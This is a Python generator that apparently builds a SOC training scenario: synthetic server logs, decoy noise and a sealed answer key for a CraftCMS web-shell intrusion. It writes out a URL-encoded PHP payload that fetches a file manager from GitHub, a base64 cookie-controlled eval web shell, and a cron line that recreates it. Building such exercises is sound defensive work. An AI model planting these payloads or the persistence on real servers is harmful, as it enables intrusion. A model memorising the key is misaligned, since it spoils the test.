"""
Genera events.yaml, noise.yaml y answer-key.yaml de SC-002.

🔒 ARCHIVO SELLADO (CLAUDE.md, frontera de aislamiento): construye la
cadena de ataque con parámetros explícitos — leerlo equivale a leer la
clave. Solo lo leen el autor del escenario y el subagente evaluador.

Se usa un generador (igual que SC-001) porque 3 días de servidor web con
cron cada pocos minutos necesitan timings consistentes y reproducibles
(semilla fija). La clave se genera acá mismo para que los evt-ids que
cita nunca se desincronicen del dataset.

    python scenarios/SC-002-webshell-linux/generate.py

Fuentes (verificadas por soc-mentor, 2026-10-21/27):
  - SensePost / Orange Cyberdefense, "Investigating an in-the-wild
    campaign using RCE in CraftCMS" (abril 2025): enumeración de asset
    IDs (404/302, python-requests/2.27.1), PHP en el parámetro `a` de
    admin/dashboard, filemanager.php de GitHub, renombrado a
    autoload_classmap.php con el mismo SHA-256, style.php / wp-22.php,
    5 IPs, segundo UA Firefox (operador manual).
  - Microsoft Defender Security Research, "Cookie-controlled PHP
    webshells" (2026-04-02): php-fpm lanzando shells, `echo | base64 -d
    > file.php`, cron que recrea el loader, permisos restrictivos.
  - Unit 42, "Threat Brief: CVE-2025-31324": comandos de reconocimiento
    Linux textuales.
  - R-22 (verificado): mail() de PHP -> popen("/bin/sh -c sendmail -t -i").
  - R-23 (verificado): www-data puede usar crontab en Debian estándar.
  - R-21: todo FileName/InitiatingProcessFileName <= 15 caracteres.
"""

import hashlib
import random
import sys
from datetime import datetime, timedelta, timezone
from pathlib import Path

import yaml

HERE = Path(__file__).resolve().parent
ROOT = HERE.parents[1]
sys.path.insert(0, str(ROOT / "scenarios" / "_tooling"))
from noise_generator import gen_linux_server_noise  # noqa: E402

rng = random.Random(2002)
noise_rng = random.Random(2002)  # para gen_linux_server_noise (determinista)

HOST = "SRV-01"
SRV_IP = "172.16.17.10"          # inventario (R-26)
DAYS = [datetime(2026, 10, 19, tzinfo=timezone.utc),   # lunes   (D1)
        datetime(2026, 10, 20, tzinfo=timezone.utc),   # martes  (D2, deploy)
        datetime(2026, 10, 21, tzinfo=timezone.utc)]   # miércoles (D3, alerta)
START = DAYS[0]
END = DAYS[-1] + timedelta(hours=23, minutes=59, seconds=59)

# ── Binarios (Debian 12, merged-usr) ──────────────────────────────────
PHPFPM = "/usr/sbin/php-fpm8.2"
SH = "/bin/sh"                    # popen()/system() usan /bin/sh literal
BASH = "/bin/bash"
CRON = "/usr/sbin/cron"
SSHD = "/usr/sbin/sshd"
SYSTEMD = "/usr/lib/systemd/systemd"
PHP = "/usr/bin/php"
CRONTAB = "/usr/bin/crontab"
UB = "/usr/bin/"

DOCROOT = "/var/www/craft/web/"
CRAFT = "/var/www/craft/"

# ── PIDs: crecientes con el tiempo, como en Linux real ────────────────
# Linux asigna PIDs en orden creciente (pid_max 4194304 en Debian 12 con
# systemd). Un PID aleatorio por evento es un rasgo artificial; acá el
# PID es función del tiempo más jitter, único en todo el dataset.
DAEMON_PID = {CRON: 611, SSHD: 652, SYSTEMD: 1}
PHPFPM_WORKERS = [388211, 388214, 388219, 388226, 388230]   # pool www, pm=dynamic
_used_pids = set(DAEMON_PID.values()) | set(PHPFPM_WORKERS)


def pid_at(dt):
    base = 400000 + int((dt - START).total_seconds() * 0.9)
    pid = base + rng.randint(0, 40)
    while pid in _used_pids:
        pid += 1
    _used_pids.add(pid)
    return pid


def day(n, hhmmss):
    h, m, s = (int(x) for x in hhmmss.split(":"))
    return DAYS[n] + timedelta(hours=h, minutes=m, seconds=s)


def iso(dt):
    return dt.strftime("%Y-%m-%dT%H:%M:%SZ")


def sha(label):
    return hashlib.sha256(label.encode()).hexdigest()


# ── Contenedores ──────────────────────────────────────────────────────
events = []   # cadena
noise = []    # benigno


def _put(ev, attck=None, step=None):
    if attck is None:
        ev["noise"] = True
        noise.append(ev)
    else:
        ev["attck"] = list(attck)
        ev["chain_step"] = step
        events.append(ev)
    return ev


def proc(dt, user, parent_image, parent_pid, image, cmdline, attck=None,
         step=None, pid=None):
    ev = {"ts": iso(dt), "type": "process_creation", "host": HOST,
          "user": user,
          "parent": {"image": parent_image, "pid": parent_pid},
          "process": {"image": image, "pid": pid or pid_at(dt),
                      "cmdline": cmdline}}
    return _put(ev, attck, step)


def net(dt, image, pid, *, direction, dst_ip, dst_port, src_ip=None,
        src_port=None, hostname=None, user=None, attck=None, step=None):
    ev = {"ts": iso(dt), "type": "network_connection", "host": HOST}
    if user:
        ev["user"] = user
    ev["process"] = {"image": image, "pid": pid}
    ev["dst"] = {"ip": dst_ip, "port": dst_port}
    if hostname:
        ev["dst"]["hostname"] = hostname
    if src_ip:
        ev["src"] = {"ip": src_ip}
        if src_port:
            ev["src"]["port"] = src_port
    ev["protocol"] = "tcp"
    ev["direction"] = direction
    return _put(ev, attck, step)


def fcreate(dt, user, image, pid, path, digest, attck=None, step=None):
    ev = {"ts": iso(dt), "type": "file_create", "host": HOST, "user": user,
          "process": {"image": image, "pid": pid},
          "file": {"path": path, "name": path.rsplit("/", 1)[-1]},
          "hashes": {"sha256": digest}}
    return _put(ev, attck, step)


def web(dt, method, url, status, ua, src_ip, nbytes, attck=None, step=None):
    ev = {"ts": iso(dt), "type": "web_request", "host": HOST,
          "method": method, "url": url, "status_code": status,
          "user_agent": ua, "src": {"ip": src_ip}, "bytes": nbytes}
    return _put(ev, attck, step)


def worker():
    return rng.choice(PHPFPM_WORKERS)


# ══════════════════════════════════════════════════════════════════════
# CADENA DE ATAQUE
# ══════════════════════════════════════════════════════════════════════

IP_A = "45.137.21.9"       # enumeración (python-requests)
IP_B = "103.75.190.44"     # explotación + primera web shell
IP_C = "91.208.197.112"    # sube archivos con filemanager
IP_D = "194.165.16.77"     # operador manual, reconocimiento (Firefox)
IP_E = "5.181.86.203"      # operador manual, persistencia (Firefox)
ATTACKER_IPS = [IP_A, IP_B, IP_C, IP_D, IP_E]

UA_PYREQ = "python-requests/2.27.1"
UA_FIREFOX_OLD = ("Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:135.0) "
                  "Gecko/20100101 Firefox/135.0")

GEN_TRANSFORM = "/index.php?p=admin/actions/assets/generate-transform"

H_FILEMANAGER = sha("alexantr/filemanager@master:filemanager.php")
H_STYLE = sha("SC-002:style.php")
H_WP22 = sha("SC-002:wp-22.php")
H_LOADER = sha("SC-002:assets/.cache.php")
H_CRONTAB_WWW_1 = sha("crontab:www-data:queue-only")      # benigno, previo
H_CRONTAB_WWW_2 = sha("crontab:www-data:queue+loader")    # tras la persistencia

F_FILEMANAGER = DOCROOT + "filemanager.php"
F_STYLE = DOCROOT + "style.php"
F_WP22 = DOCROOT + "wp-22.php"
F_RENAMED = DOCROOT + "autoload_classmap.php"
F_LOADER = DOCROOT + "assets/.cache.php"
F_CRONTAB = "/var/spool/cron/crontabs/www-data"

LOADER_B64 = "PD9waHAgQGV2YWwoYmFzZTY0X2RlY29kZSgkX0NPT0tJRVsiZCJdKSk7ID8+"

chain = {}   # nombre -> evento (para la clave)

# ── Fase 0 · D1 madrugada · enumeración de asset IDs (SensePost) ──────
t = day(0, "03:14:07")
enum_events = []
N_ENUM = 240
HIT_AT = 233
for i in range(N_ENUM):
    status = 302 if i == HIT_AT else 404
    nbytes = 0 if status == 302 else rng.choice([3211, 3211, 3214])
    enum_events.append(web(t, "POST", GEN_TRANSFORM, status, UA_PYREQ, IP_A,
                           nbytes, attck=["T1190"], step=1))
    t += timedelta(seconds=rng.choice([0, 1, 1, 1, 2]))
chain["enum_hit"] = enum_events[HIT_AT]
chain["enum_first"] = enum_events[0]

# ── Fase 1 · D1 · explotación + descarga de filemanager.php ───────────
payload = ("%3C%3Fphp+file_put_contents%28%27filemanager.php%27%2C"
           "file_get_contents%28%27https%3A%2F%2Fraw.githubusercontent.com"
           "%2Falexantr%2Ffilemanager%2Fmaster%2Ffilemanager.php%27%29%29%3B%3F%3E")
GH_IP = "185.199.108.133"   # rango real de raw.githubusercontent.com (Fastly)

drops = []
for k, hhmmss in enumerate(["05:41:02", "05:58:40", "06:20:15"]):
    t0 = day(0, hhmmss)
    w = worker()
    e1 = web(t0, "GET", "/index.php?p=admin/dashboard&a=" + payload, 302,
             UA_PYREQ, IP_B, 0, attck=["T1190"], step=2)
    sess = "sess_" + "".join(rng.choices("abcdefghijklmnopqrstuv0123456789",
                                         k=26))
    e2 = fcreate(t0 + timedelta(seconds=1), "www-data", PHPFPM, w,
                 "/var/lib/php/sessions/" + sess, sha("sess:" + sess),
                 attck=["T1190"], step=2)
    e3 = web(t0 + timedelta(seconds=4), "POST", GEN_TRANSFORM, 200,
             UA_PYREQ, IP_B, 0, attck=["T1190"], step=2)
    e4 = net(t0 + timedelta(seconds=5), PHPFPM, w, direction="outbound",
             dst_ip=GH_IP, dst_port=443, hostname="raw.githubusercontent.com",
             user="www-data", attck=["T1105"], step=3)
    e5 = fcreate(t0 + timedelta(seconds=6), "www-data", PHPFPM, w,
                 F_FILEMANAGER, H_FILEMANAGER,
                 attck=["T1105", "T1505.003"], step=3)
    drops.append((e1, e2, e3, e4, e5))
chain["exploit_get"] = drops[0][0]
chain["exploit_sess"] = drops[0][1]
chain["exploit_post"] = drops[0][2]
chain["github"] = drops[0][3]
chain["filemanager_create"] = drops[0][4]
chain["filemanager_test"] = web(day(0, "06:21:03"), "GET", "/filemanager.php",
                                200, UA_PYREQ, IP_B, 18422,
                                attck=["T1505.003"], step=3)

# ── Fase 2 · D2 madrugada · subida de archivos y renombrado ───────────
t0 = day(1, "02:07:31")
chain["c_get_fm"] = web(t0, "GET", "/filemanager.php", 200, UA_PYREQ, IP_C,
                        18422, attck=["T1505.003"], step=4)
w = worker()
chain["c_upload_style"] = web(t0 + timedelta(seconds=38), "POST",
                              "/filemanager.php?p=&upload", 200, UA_PYREQ,
                              IP_C, 412, attck=["T1505.003", "T1105"], step=4)
chain["style_create"] = fcreate(t0 + timedelta(seconds=38), "www-data",
                                PHPFPM, w, F_STYLE, H_STYLE,
                                attck=["T1505.003", "T1105"], step=4)
w = worker()
chain["c_upload_wp22"] = web(t0 + timedelta(seconds=71), "POST",
                             "/filemanager.php?p=&upload", 200, UA_PYREQ,
                             IP_C, 412, attck=["T1505.003", "T1105"], step=4)
chain["wp22_create"] = fcreate(t0 + timedelta(seconds=71), "www-data",
                               PHPFPM, w, F_WP22, H_WP22,
                               attck=["T1505.003", "T1105"], step=4)
w = worker()
chain["c_rename"] = web(t0 + timedelta(seconds=115), "POST",
                        "/filemanager.php?p=", 302, UA_PYREQ, IP_C, 0,
                        attck=["T1036.005"], step=4)
chain["renamed_create"] = fcreate(t0 + timedelta(seconds=115), "www-data",
                                  PHPFPM, w, F_RENAMED, H_FILEMANAGER,
                                  attck=["T1036.005", "T1505.003"], step=4)
chain["c_get_renamed"] = web(t0 + timedelta(seconds=140), "GET",
                             "/autoload_classmap.php", 200, UA_PYREQ, IP_C,
                             18422, attck=["T1505.003", "T1036.005"], step=4)
chain["c_get_style"] = web(t0 + timedelta(seconds=162), "GET", "/style.php",
                           200, UA_PYREQ, IP_C, 0,
                           attck=["T1505.003"], step=4)

# ── Fase 3 · D3 · operador manual, reconocimiento (dispara ALERT-08) ──
# Web shell controlada por cookie (Microsoft): el comando NO aparece en
# la URL — el access log solo muestra GET /style.php. Correlacionar
# access log y procesos por tiempo es el pivote.
# dash (el /bin/sh de Debian) ejecuta el último comando de `sh -c` con
# exec, sin fork (optimización de 2011, "Optimize dash -c 'command' to
# avoid a fork"). Por eso un comando simple se representa como UN evento
# de sh con la línea completa; solo los pipelines/subshells forkean
# hijos. Mismo criterio en el ruido (sendmail, cola de Craft).
RECON = [
    # (hora, comando, técnicas) — comandos textuales de Unit 42
    ("13:52:18", "uname -a", ["T1082"]),
    ("13:53:30", "cat /etc/issue", ["T1082"]),
    ("13:54:02", "cat /etc/hosts", ["T1016"]),
    ("13:54:40", "cat /etc/resolv.conf", ["T1016"]),
    ("13:56:11", "ps -ef", ["T1057"]),
    # Debian 12 no instala net-tools: netstat no existe. [ADAPT] El
    # operador repite con `ss` (iproute2, sí instalado).
    ("13:57:03", "netstat -tenp", ["T1049"]),
    ("13:57:29", "ss -tunap", ["T1049"]),
    ("13:59:45", "crontab -l", []),
    ("14:01:12", "last -n 30", ["T1033"]),
    ("14:02:40", "df -a", ["T1082"]),
]
recon_sh = []
for hhmmss, cmd, techs in RECON:
    t0 = day(2, hhmmss)
    web(t0, "GET", "/style.php", 200, UA_FIREFOX_OLD, IP_D,
        rng.randint(180, 4200), attck=["T1505.003"], step=5)
    w = worker()
    sh_ev = proc(t0 + timedelta(seconds=1), "www-data", PHPFPM, w, SH,
                 f'sh -c "{cmd}"', attck=["T1059.004", "T1505.003"] + techs,
                 step=5)
    recon_sh.append(sh_ev)
chain["alert_sh"] = recon_sh[0]
ALERT_TS = recon_sh[0]["ts"]

# wp-22.php: el segundo operador la toca antes de volver a style.php
chain["e_get_wp22"] = web(day(2, "16:29:57"), "GET", "/wp-22.php", 200,
                          UA_FIREFOX_OLD, IP_E, 1290,
                          attck=["T1505.003"], step=6)

# ── Fase 4 · D3 · persistencia que se auto-repara (Microsoft) ─────────
# El pipeline sí forkea: base64 es un proceso hijo del sh y es quien
# abre el archivo destino (la redirección se resuelve en ese hijo).
t0 = day(2, "16:31:20")
web(t0, "GET", "/style.php", 200, UA_FIREFOX_OLD, IP_E, 0,
    attck=["T1505.003"], step=6)
w = worker()
drop_cmd = f"echo {LOADER_B64} | base64 -d > {F_LOADER}"
chain["drop_sh"] = proc(t0 + timedelta(seconds=1), "www-data", PHPFPM, w,
                        SH, f'sh -c "{drop_cmd}"',
                        attck=["T1059.004", "T1027", "T1140"], step=6)
chain["drop_b64"] = proc(t0 + timedelta(seconds=1), "www-data", SH,
                         chain["drop_sh"]["process"]["pid"], UB + "base64",
                         "base64 -d", attck=["T1140"], step=6)
chain["loader_create"] = fcreate(t0 + timedelta(seconds=1), "www-data",
                                 UB + "base64",
                                 chain["drop_b64"]["process"]["pid"],
                                 F_LOADER, H_LOADER,
                                 attck=["T1505.003", "T1027", "T1140"], step=6)

t0 = day(2, "16:32:05")
web(t0, "GET", "/style.php", 200, UA_FIREFOX_OLD, IP_E, 0,
    attck=["T1505.003"], step=6)
w = worker()
chain["chmod_sh"] = proc(t0 + timedelta(seconds=1), "www-data", PHPFPM, w,
                         SH, f'sh -c "chmod 444 {F_LOADER}"',
                         attck=["T1059.004", "T1222.002"], step=6)

CRON_LINE = (f"*/5 * * * * [ -f {F_LOADER} ] || echo {LOADER_B64} "
             f"| base64 -d > {F_LOADER}")
t0 = day(2, "16:33:48")
web(t0, "GET", "/style.php", 200, UA_FIREFOX_OLD, IP_E, 0,
    attck=["T1505.003"], step=6)
w = worker()
chain["cron_sh"] = proc(t0 + timedelta(seconds=1), "www-data", PHPFPM, w, SH,
                        f"sh -c \"(crontab -l; echo '{CRON_LINE}') | crontab -\"",
                        attck=["T1059.004", "T1053.003"], step=6)
proc(t0 + timedelta(seconds=1), "www-data", SH,
     chain["cron_sh"]["process"]["pid"], CRONTAB, "crontab -l",
     attck=["T1053.003"], step=6)
chain["crontab_install"] = proc(t0 + timedelta(seconds=1), "www-data", SH,
                                chain["cron_sh"]["process"]["pid"], CRONTAB,
                                "crontab -", attck=["T1053.003"], step=6)
chain["crontab_file"] = fcreate(t0 + timedelta(seconds=2), "www-data",
                                CRONTAB,
                                chain["crontab_install"]["process"]["pid"],
                                F_CRONTAB, H_CRONTAB_WWW_2,
                                attck=["T1053.003"], step=6)

# Cron corre la línea cada 5 minutos hasta el corte del dataset. El
# archivo existe, así que `[ -f ]` corta: solo el sh, sin hijo.
cron_runs = []
t = day(2, "16:35:00")
while t <= END:
    cron_runs.append(proc(t + timedelta(seconds=rng.randint(0, 1)), "www-data",
                          CRON, DAEMON_PID[CRON], SH,
                          f'sh -c "[ -f {F_LOADER} ] || echo {LOADER_B64} '
                          f'| base64 -d > {F_LOADER}"',
                          attck=["T1053.003"], step=7))
    t += timedelta(minutes=5)
chain["cron_first"] = cron_runs[0]


# ══════════════════════════════════════════════════════════════════════
# RUIDO BENIGNO (con los 6 señuelos de diseño D1-D6)
# ══════════════════════════════════════════════════════════════════════
decoys = {k: [] for k in ("D1", "D2", "D3", "D4", "D5", "D6")}

UA_BROWSERS = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/141.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/141.0.0.0 Safari/537.36 Edg/141.0.0.0",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/18.6 Safari/605.1.15",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 18_6 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/18.6 Mobile/15E148 Safari/604.1",
    "Mozilla/5.0 (Linux; Android 15; SM-A556E) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/141.0.0.0 Mobile Safari/537.36",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:144.0) Gecko/20100101 Firefox/144.0",
]
UA_CORP = UA_BROWSERS[:2]

PORTAL_PAGES = [("/", 200, 24310), ("/clientes", 200, 18877),
                ("/clientes/facturas", 200, 21455), ("/contacto", 200, 9120),
                ("/clientes/turnos", 200, 15002),
                ("/assets/img/logo-acme.svg", 200, 4211),
                ("/assets/css/site.css", 200, 38120),
                ("/assets/js/site.js", 200, 51344),
                ("/favicon.ico", 200, 1150)]
INTRANET_PAGES = [("/rrhh", 200, 20114), ("/rrhh/recibos", 200, 16730),
                  ("/rrhh/licencias", 200, 14588),
                  ("/rrhh/novedades", 200, 22410),
                  ("/assets/css/site.css", 200, 38120)]

# Curva diurna (tráfico del portal, UTC). Pico en horario laboral.
HOUR_W = [2, 1, 1, 1, 1, 1, 2, 4, 7, 9, 10, 10, 9, 9, 10, 10, 9, 8, 7, 6, 5, 4, 3, 2]


def ext_ip():
    first = rng.choice([181, 186, 190, 200, 201, 152, 170])
    return f"{first}.{rng.randint(0, 255)}.{rng.randint(0, 255)}.{rng.randint(1, 254)}"


INTERNAL_CLIENTS = [f"172.16.20.{i}" for i in range(11, 41)]
IT_ADMIN_IP = "172.16.20.14"

for d in range(3):
    # Visitantes del portal público (muestreado, R-15/R-16)
    for _ in range(rng.randint(24, 30)):
        hour = rng.choices(range(24), weights=HOUR_W, k=1)[0]
        t = DAYS[d] + timedelta(hours=hour, minutes=rng.randint(0, 59),
                                seconds=rng.randint(0, 59))
        ip, ua = ext_ip(), rng.choice(UA_BROWSERS)
        for _ in range(rng.randint(3, 6)):
            url, st, b = rng.choice(PORTAL_PAGES)
            if rng.random() < 0.15:
                st, b = 304, 0
            web(t, "GET", url, st, ua, ip, b)
            t += timedelta(seconds=rng.randint(1, 40))
        if rng.random() < 0.3:   # login de cliente
            web(t, "POST", "/index.php?p=actions/users/login", 302, ua, ip, 0)
            if rng.random() < 0.6:
                fname = "sess_" + "".join(rng.choices("abcdefghijklmnopqrstuv0123456789", k=26))
                fcreate(t, "www-data", PHPFPM, worker(),
                        "/var/lib/php/sessions/" + fname, sha(fname))

    # Intranet RRHH (horario laboral, clientes internos)
    for _ in range(rng.randint(18, 24)):
        t = DAYS[d] + timedelta(hours=rng.randint(8, 17),
                                minutes=rng.randint(0, 59),
                                seconds=rng.randint(0, 59))
        ip, ua = rng.choice(INTERNAL_CLIENTS), rng.choice(UA_CORP)
        for _ in range(rng.randint(2, 4)):
            url, st, b = rng.choice(INTRANET_PAGES)
            web(t, "GET", url, st, ua, ip, b)
            t += timedelta(seconds=rng.randint(2, 50))
        fname = "sess_" + "".join(rng.choices("abcdefghijklmnopqrstuv0123456789", k=26))
        fcreate(t, "www-data", PHPFPM, worker(),
                "/var/lib/php/sessions/" + fname, sha(fname))

    # D1 · la intranet manda notificaciones: POST de licencia -> mail()
    # -> popen("/bin/sh -c '/usr/sbin/sendmail -t -i'") (R-22). dash hace
    # exec de sendmail: un solo evento, el sh con la línea completa.
    for _ in range(rng.randint(12, 17)):
        t = DAYS[d] + timedelta(hours=rng.randint(8, 17),
                                minutes=rng.randint(0, 59),
                                seconds=rng.randint(0, 59))
        ip = rng.choice(INTERNAL_CLIENTS)
        web(t, "POST", "/index.php?p=actions/rrhh/licencias/enviar", 302,
            rng.choice(UA_CORP), ip, 0)
        w = worker()
        decoys["D1"].append(proc(t + timedelta(seconds=1), "www-data",
                                 PHPFPM, w, SH,
                                 'sh -c "/usr/sbin/sendmail -t -i"'))

    # Craft escribe plantillas compiladas (.php) y caché en storage/,
    # fuera del docroot — php-fpm escribiendo .php es rutina.
    for _ in range(rng.randint(6, 10)):
        t = DAYS[d] + timedelta(hours=rng.choices(range(24), weights=HOUR_W)[0],
                                minutes=rng.randint(0, 59),
                                seconds=rng.randint(0, 59))
        h = "%02x" % rng.randrange(256)
        name = "%040x" % rng.getrandbits(160)
        fcreate(t, "www-data", PHPFPM, worker(),
                f"{CRAFT}storage/runtime/compiled_templates/{h}/{name}.php",
                sha(name))

    # Craft consulta actualizaciones (php-fpm saliente legítimo)
    for hhmm in ("04:10", "16:10"):
        t = DAYS[d] + timedelta(hours=int(hhmm[:2]), minutes=int(hhmm[3:]),
                                seconds=rng.randint(0, 59))
        net(t, PHPFPM, worker(), direction="outbound", dst_ip="104.26.6.142",
            dst_port=443, hostname="api.craftcms.com", user="www-data")

    # D2 · worker de cola de Craft vía cron de www-data, cada 10 min.
    # cron -> sh -c "<línea>" (dash hace exec de php: un solo evento).
    # [ADAPT] cada 10 min en vez de 1 por volumen (R-16).
    t = DAYS[d]
    while t < DAYS[d] + timedelta(days=1):
        tt = t + timedelta(seconds=rng.randint(0, 1))
        decoys["D2"].append(proc(tt, "www-data", CRON, DAEMON_PID[CRON], SH,
                                 'sh -c "php /var/www/craft/craft queue/run"'))
        t += timedelta(minutes=10)

    # D4 · certbot (timer de systemd) y apt (apt-daily)
    t = DAYS[d] + timedelta(hours=rng.choice([3, 15]), minutes=rng.randint(0, 59),
                            seconds=rng.randint(0, 59))
    c = proc(t, "root", SYSTEMD, DAEMON_PID[SYSTEMD], UB + "certbot",
             "/usr/bin/certbot -q renew")
    n = net(t + timedelta(seconds=2), UB + "certbot", c["process"]["pid"],
            direction="outbound", dst_ip="172.65.32.248", dst_port=443,
            hostname="acme-v02.api.letsencrypt.org", user="root")
    decoys["D4"] += [c, n]

# Ruido base del generador compartido (gen_linux_server_noise): de su
# pool salen los cmdlines de apt y de las sesiones SSH de IT. El resto de
# sus apps se modela arriba con linaje y horario coherentes (un worker de
# cola a horas al azar, o sendmail sin el sh de popen, sería un rasgo
# artificial más visible que la ausencia).
apt_cmds, it_cmds = set(), set()
for d in range(3):
    for e in gen_linux_server_noise(noise_rng, [HOST], DAYS[d].strftime("%Y-%m-%d")):
        if e["process"]["image"].endswith("/apt-get"):
            apt_cmds.add(e["process"]["cmdline"])
        elif e["process"]["image"] == "/bin/bash":
            it_cmds.add(e["process"]["cmdline"])
APT_UPDATE = next(c for c in sorted(apt_cmds) if "update" in c) if apt_cmds else "/usr/bin/apt-get update"
APT_UPGRADE = next((c for c in sorted(apt_cmds) if "upgrade" in c), "/usr/bin/apt-get upgrade -y")
for d in range(3):
    # apt-daily (update) y apt-daily-upgrade, una vez por día cada uno
    for cmd, hh in ((APT_UPDATE, rng.randint(1, 5)), (APT_UPGRADE, 6)):
        t = DAYS[d] + timedelta(hours=hh, minutes=rng.randint(0, 59),
                                seconds=rng.randint(0, 59))
        a = proc(t, "root", SH, pid_at(t - timedelta(seconds=3)),
                 UB + "apt-get", cmd)
        decoys["D4"].append(a)
        if "update" in cmd:
            hp = pid_at(t + timedelta(seconds=1))
            decoys["D4"].append(net(
                t + timedelta(seconds=1), "/usr/lib/apt/methods/http", hp,
                direction="outbound", dst_ip="151.101.2.132", dst_port=80,
                hostname="deb.debian.org", user="_apt"))

IT_CMDS = sorted(it_cmds | {
    "systemctl status nginx", "systemctl status php8.2-fpm",
    "systemctl list-timers", "journalctl -u nginx -n 50",
    "journalctl -u php8.2-fpm --since today", "df -h /var/www",
    "tail -n 200 /var/log/nginx/error.log",
    "systemctl reload nginx", "systemctl restart php8.2-fpm",
    "sudo nginx -t", "sudo tail -n 100 /var/log/nginx/error.log",
    "sudo -u www-data php /var/www/craft/craft clear-caches/all",
    "ls -la /var/www/craft/web", "ls -la /var/www/craft/storage/logs",
    "ls -la /var/www/craft/web/assets", "ls -lt /var/log/nginx",
    "df -h / /var", "df -h /var/lib/php", "df -i /var",
    "tail -n 50 /var/log/php8.2-fpm.log",
    "tail -n 500 /var/www/craft/storage/logs/web.log",
    "systemctl status cron"})


_it_queue = []


def next_it_cmd():
    """Recorre el pool barajado sin repetir hasta agotarlo: un admin no
    corre el mismo comando en cada sesión (R2 de realism_lint)."""
    if not _it_queue:
        _it_queue.extend(rng.sample(IT_CMDS, k=len(IT_CMDS)))
    return _it_queue.pop()


def it_session(t, cmds):
    """sshd (sesión) -> bash -> comandos, usuario deploy, desde IT-PC."""
    sshd_pid = pid_at(t)
    n = net(t, SSHD, DAEMON_PID[SSHD], direction="inbound", dst_ip=SRV_IP,
            dst_port=22, src_ip=IT_ADMIN_IP, src_port=rng.randint(49152, 65535))
    bash_pid = pid_at(t + timedelta(seconds=2))
    out = [n]
    tt = t + timedelta(seconds=rng.randint(20, 60))
    for cmd in cmds:
        first = cmd.split()[0]
        if cmd.startswith("systemctl reload") or cmd.startswith("systemctl restart"):
            img, cmd = UB + "sudo", "sudo " + cmd
        elif first == "php":
            img = PHP
        else:
            img = UB + first
        out.append(proc(tt, "deploy", BASH, bash_pid, img, cmd))
        tt += timedelta(seconds=rng.randint(15, 240))
    return out, tt


for d in range(3):
    for _ in range(rng.randint(1, 3)):
        t = DAYS[d] + timedelta(hours=rng.randint(9, 16),
                                minutes=rng.randint(0, 59),
                                seconds=rng.randint(0, 59))
        evs, _ = it_session(t, [next_it_cmd() for _ in range(rng.randint(2, 4))])
        decoys["D5"] += evs

# D3 · deploy de los martes (D2): composer escribe vendor/composer/
# autoload_classmap.php — mismo nombre que la web shell renombrada, otra
# ruta, otro proceso, otro usuario, otro hash.
t = day(1, "10:12:40")
evs, tt = it_session(t, ["git -C /var/www/craft pull --ff-only",
                         "php /usr/local/bin/composer install --no-dev --optimize-autoloader"])
decoys["D5"] += evs
composer_ev = evs[-1]
cpid = composer_ev["process"]["pid"]
ctime = datetime.strptime(composer_ev["ts"], "%Y-%m-%dT%H:%M:%SZ").replace(tzinfo=timezone.utc)
for k, fname in enumerate(["autoload_classmap.php", "autoload_namespaces.php",
                           "autoload_psr4.php", "autoload_real.php",
                           "autoload_static.php", "autoload_files.php",
                           "installed.php"]):
    decoys["D3"].append(fcreate(ctime + timedelta(seconds=9 + k), "deploy",
                                PHP, cpid, f"{CRAFT}vendor/composer/{fname}",
                                sha(f"composer-2026-10-20:{fname}")))
decoys["D3"].append(fcreate(ctime + timedelta(seconds=9), "deploy", PHP, cpid,
                            f"{CRAFT}vendor/autoload.php",
                            sha("composer-2026-10-20:autoload.php")))
evs, tt = it_session(tt + timedelta(minutes=2),
                     ["systemctl reload php8.2-fpm", "systemctl status php8.2-fpm"])
decoys["D5"] += evs
# Tras el deploy Craft republica sus recursos del panel en el docroot
# (web/cpresources/) — php-fpm escribiendo en web/ también es rutina.
t = tt + timedelta(minutes=6)
bundle = "%08x" % rng.getrandbits(32)
for k, fname in enumerate(["css/cp.css", "js/cp.js", "js/cp.js.map",
                           "css/cp.css.map", "images/craft.svg"]):
    fcreate(t + timedelta(seconds=k), "www-data", PHPFPM, worker(),
            f"{DOCROOT}cpresources/{bundle}/{fname}", sha(bundle + fname))

# Admin de IT usando el panel de Craft (misma URL base que la explotación,
# sin el parámetro `a`), y transformaciones de imágenes legítimas.
for d, hhmmss in [(0, "11:02:10"), (1, "10:31:44"), (1, "15:20:03"), (2, "09:47:30")]:
    t = day(d, hhmmss)
    web(t, "GET", "/index.php?p=admin/dashboard", 200, UA_CORP[0], IT_ADMIN_IP, 30512)
    for k in range(rng.randint(1, 3)):
        web(t + timedelta(seconds=30 + 20 * k), "POST", GEN_TRANSFORM, 200,
            UA_CORP[0], IT_ADMIN_IP, 196)

# El crontab de www-data ya existía antes del ataque (con la línea del
# worker de cola): su escritura original es anterior a la ventana.

# D6 · escáneres de internet: 404 a rutas típicas
SCAN_PATHS = ["/wp-login.php", "/.env", "/xmlrpc.php", "/.git/config",
              "/phpmyadmin/index.php", "/admin/config.php",
              "/vendor/phpunit/phpunit/src/Util/PHP/eval-stdin.php",
              "/cgi-bin/luci/;stok=/locale", "/boaform/admin/formLogin",
              "/wp-content/plugins/", "/.aws/credentials", "/server-status"]
SCAN_UAS = ["Mozilla/5.0 zgrab/0.x", "Go-http-client/1.1", "curl/8.5.0",
            "Mozilla/5.0 (compatible; CensysInspect/1.1; +https://about.censys.io/)",
            "python-requests/2.31.0", "Mozilla/5.0 (X11; Linux x86_64; rv:109.0) Gecko/20100101 Firefox/115.0"]
for d in range(3):
    for _ in range(rng.randint(7, 10)):
        t = DAYS[d] + timedelta(hours=rng.randint(0, 23), minutes=rng.randint(0, 59),
                                seconds=rng.randint(0, 59))
        ip = f"{rng.choice([45, 64, 79, 89, 94, 141, 147, 162, 167, 193, 212])}.{rng.randint(0, 255)}.{rng.randint(0, 255)}.{rng.randint(1, 254)}"
        ua = rng.choice(SCAN_UAS)
        for path in rng.sample(SCAN_PATHS, k=rng.randint(1, 4)):
            decoys["D6"].append(web(t, "GET", path, 404, ua, ip, 3211))
            t += timedelta(seconds=rng.randint(0, 3))

